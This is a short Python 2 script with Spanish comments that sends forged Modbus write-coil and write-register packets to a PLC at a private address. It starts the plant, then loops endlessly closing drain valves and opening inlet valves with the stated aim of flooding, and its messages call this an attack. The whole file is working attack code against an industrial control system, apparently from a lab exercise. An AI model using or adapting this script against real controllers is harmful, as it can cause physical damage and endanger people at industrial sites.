import socket
import struct
import time
import sys

# CONFIGURACION
plc_ip = "192.168.95.2"
plc_port = 502

def write_reg(address, value):
    # Crea el paquete Modbus Funcion 06 (Escribir Registro)
    proto = b'\x00\x00\x00\x06\x01\x06'
    addr = struct.pack('>H', address)
    val = struct.pack('>H', value)
    return b'\x00\x01' + proto + addr + val

def write_coil(address, state):
    # Crea el paquete Modbus Funcion 05 (Escribir Bobina/Boton)
    proto = b'\x00\x00\x00\x06\x01\x05'
    addr = struct.pack('>H', address)
    val = b'\xFF\x00' if state else b'\x00\x00'
    return b'\x00\x01' + proto + addr + val

try:
    print "[*] Conectando al PLC " + plc_ip + "..."
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(3)
    s.connect((plc_ip, plc_port))
    print "[+] CONECTADO. INICIANDO INYECCION MASIVA..."

    # 1. Asegurar que la planta este encendida (START)
    s.send(write_coil(0, True))
    time.sleep(0.5)

    while True:
        # ESTRATEGIA: CERRAR SALIDAS (0,1) Y ABRIR ENTRADAS (2,3,4)
        
        # Registros 0 y 1: CERRAR (Valor 0) para tapar el desague
        s.send(write_reg(0, 0))
        s.send(write_reg(1, 0))
        
        # Registros 2, 3, 4: ABRIR (Valor 100) para inundar
        s.send(write_reg(2, 100))
        s.send(write_reg(3, 100))
        s.send(write_reg(4, 100))
        
        # Feedback visual (puntitos)
        sys.stdout.write(".")
        sys.stdout.flush()
        
        # Pausa para no saturar la red demasiado rapido
        time.sleep(0.1)

except KeyboardInterrupt:
    print "\n[*] Ataque detenido."
    s.close()
except Exception as e:
    print "\n[-] Error: " + str(e)